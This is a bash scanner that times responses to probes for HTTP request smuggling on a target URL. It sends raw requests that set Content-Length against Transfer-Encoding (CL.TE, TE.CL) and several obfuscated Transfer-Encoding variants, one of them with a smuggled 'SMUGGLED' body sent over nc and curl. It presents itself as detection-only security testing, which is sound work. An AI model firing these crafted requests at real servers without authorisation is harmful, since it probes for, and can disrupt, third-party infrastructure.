#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to test for HTTP request smuggling"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

DOMAIN=$(echo "$TARGET" | sed -E 's~https?://~~' | cut -d'/' -f1)
PORT=$(echo "$DOMAIN" | grep -oE ':[0-9]+$' | tr -d ':' || true)
HOSTNAME=$(echo "$DOMAIN" | sed 's/:[0-9]*$//')
[ -z "$PORT" ] && { echo "$TARGET" | grep -q "^https" && PORT=443 || PORT=80; }

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
FINDINGS=()

echo "[*] Starting HTTP Request Smuggling detection on $TARGET" >&2
echo "[*] NOTE: Detection only, no exploitation. Timing-based - may have false positives." >&2

measure_response_time() {
  local url="$1"
  shift
  local extra_args=("$@")
  local start end elapsed

  start=$(date +%s%N)
  curl -sk -m 35 -o /dev/null "${extra_args[@]}" "$url" 2>/dev/null || true
  end=$(date +%s%N)
  elapsed=$(( (end - start) / 1000000 ))
  echo "$elapsed"
}

# Baseline measurement (normal request)
echo "[*] Measuring baseline response time..." >&2
BASELINE_1=$(measure_response_time "$TARGET")
BASELINE_2=$(measure_response_time "$TARGET")
BASELINE=$(( (BASELINE_1 + BASELINE_2) / 2 ))
echo "[*] Baseline: ${BASELINE}ms" >&2

# CL.TE test: Send request that frontend uses CL, backend uses TE
# If backend hangs waiting for chunk terminator, timeout indicates CL.TE
test_cl_te() {
  local url="$1"

  # Craft a request with conflicting CL and TE
  # Content-Length says 4 bytes, but we send chunked encoding
  # A vulnerable backend (using TE) will wait for chunk terminator
  local cl_te_payload
  cl_te_payload=$(printf 'POST / HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX' "$HOSTNAME")

  local start end elapsed result
  start=$(date +%s%N)

  # Use nc or curl with raw HTTP
  if command -v nc &>/dev/null; then
    result=$(echo -e "$cl_te_payload" | nc -w 10 "$HOSTNAME" "$PORT" 2>/dev/null || true)
  else
    result=$(curl -sk -m 12 \
      -X POST \
      -H "Transfer-Encoding: chunked" \
      -H "Content-Length: 6" \
      --data-binary $'0\r\n\r\nX' \
      "$url" 2>/dev/null || true)
  fi

  end=$(date +%s%N)
  elapsed=$(( (end - start) / 1000000 ))

  local vulnerable=false
  local detail=""

  # If significantly slower than baseline, potential CL.TE
  local threshold=$(( BASELINE * 3 ))
  if [ "$elapsed" -gt 10000 ]; then
    vulnerable=true
    detail="CL.TE potential: Response took ${elapsed}ms (baseline: ${BASELINE}ms) - timeout suggests backend parsed TE header"
  elif [ "$elapsed" -gt "$threshold" ] && [ "$elapsed" -gt 3000 ]; then
    vulnerable=true
    detail="CL.TE possible: Response took ${elapsed}ms vs baseline ${BASELINE}ms"
  fi

  echo "{\"test\":\"CL.TE\",\"url\":\"$(echo "$url" | sed 's/"/\\"/g')\",\"response_time_ms\":$elapsed,\"baseline_ms\":$BASELINE,\"vulnerable\":$vulnerable,\"severity\":\"high\",\"detail\":\"$(echo "$detail" | sed 's/"/\\"/g')\"}"
}

# TE.CL test: Frontend uses TE, backend uses CL
test_te_cl() {
  local url="$1"

  local start end elapsed
  start=$(date +%s%N)

  # Send chunked request where CL is shorter than actual body
  result=$(curl -sk -m 12 \
    -X POST \
    -H "Transfer-Encoding: chunked" \
    -H "Content-Length: 3" \
    --data-binary $'8\r\nSMUGGLED\r\n0\r\n\r\n' \
    "$url" 2>/dev/null || true)

  end=$(date +%s%N)
  elapsed=$(( (end - start) / 1000000 ))

  local vulnerable=false
  local detail=""
  local threshold=$(( BASELINE * 3 ))

  if [ "$elapsed" -gt 10000 ]; then
    vulnerable=true
    detail="TE.CL potential: Response took ${elapsed}ms - backend may be waiting for more data per CL"
  elif [ "$elapsed" -gt "$threshold" ] && [ "$elapsed" -gt 3000 ]; then
    vulnerable=true
    detail="TE.CL possible: ${elapsed}ms vs baseline ${BASELINE}ms"
  fi

  echo "{\"test\":\"TE.CL\",\"url\":\"$(echo "$url" | sed 's/"/\\"/g')\",\"response_time_ms\":$elapsed,\"baseline_ms\":$BASELINE,\"vulnerable\":$vulnerable,\"severity\":\"high\",\"detail\":\"$(echo "$detail" | sed 's/"/\\"/g')\"}"
}

# TE.TE test: Both frontend and backend support TE but with obfuscation
test_te_te() {
  local url="$1"
  local te_variant="$2"
  local test_name="TE.TE_${te_variant//[^a-zA-Z0-9]/_}"

  local start end elapsed
  start=$(date +%s%N)

  result=$(curl -sk -m 12 \
    -X POST \
    -H "Transfer-Encoding: $te_variant" \
    -H "Transfer-Encoding: chunked" \
    --data-binary $'0\r\n\r\n' \
    "$url" 2>/dev/null || true)

  end=$(date +%s%N)
  elapsed=$(( (end - start) / 1000000 ))

  local vulnerable=false
  local detail=""
  local threshold=$(( BASELINE * 3 ))

  if [ "$elapsed" -gt 10000 ]; then
    vulnerable=true
    detail="TE.TE obfuscation ($te_variant) potential: ${elapsed}ms response time"
  elif [ "$elapsed" -gt "$threshold" ] && [ "$elapsed" -gt 3000 ]; then
    vulnerable=true
    detail="TE.TE obfuscation ($te_variant) possible: ${elapsed}ms vs baseline ${BASELINE}ms"
  fi

  local te_safe
  te_safe=$(echo "$te_variant" | sed 's/"/\\"/g')
  echo "{\"test\":\"$test_name\",\"te_variant\":\"$te_safe\",\"url\":\"$(echo "$url" | sed 's/"/\\"/g')\",\"response_time_ms\":$elapsed,\"baseline_ms\":$BASELINE,\"vulnerable\":$vulnerable,\"severity\":\"high\",\"detail\":\"$(echo "$detail" | sed 's/"/\\"/g')\"}"
}

# Run tests
echo "[*] Testing CL.TE..." >&2
RESULT=$(test_cl_te "$TARGET")
FINDINGS+=("$RESULT")

echo "[*] Testing TE.CL..." >&2
RESULT=$(test_te_cl "$TARGET")
FINDINGS+=("$RESULT")

# TE.TE variants
TE_VARIANTS=(
  "chunked, chunked"
  "chunked\t"
  "xchunked"
  " chunked"
  "CHUNKED"
  "chunked "
  "x"
)

echo "[*] Testing TE.TE variants..." >&2
for variant in "${TE_VARIANTS[@]}"; do
  RESULT=$(test_te_te "$TARGET" "$variant")
  FINDINGS+=("$RESULT")
done

FINDINGS_JSON=$(printf '%s\n' "${FINDINGS[@]}" | jq -s '.')
VULNERABLE_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.vulnerable == true)] | length')

cat > "$OUTPUT_DIR/smuggling_results.json" <<EOF
{
  "scan_type": "http_smuggling",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "baseline_response_ms": $BASELINE,
  "note": "Timing-based detection only. False positives are common. Confirm manually with Burp Suite HTTP Request Smuggler extension.",
  "summary": {
    "total_tests": ${#FINDINGS[@]},
    "potential_vulnerable": $VULNERABLE_COUNT
  },
  "findings": $FINDINGS_JSON
}
EOF

echo "[*] HTTP smuggling check complete. Results: $OUTPUT_DIR/smuggling_results.json" >&2
echo "[*] Potential vulnerabilities detected: $VULNERABLE_COUNT" >&2
echo "[*] NOTE: Verify manually - timing-based detection has false positives" >&2

exit 0
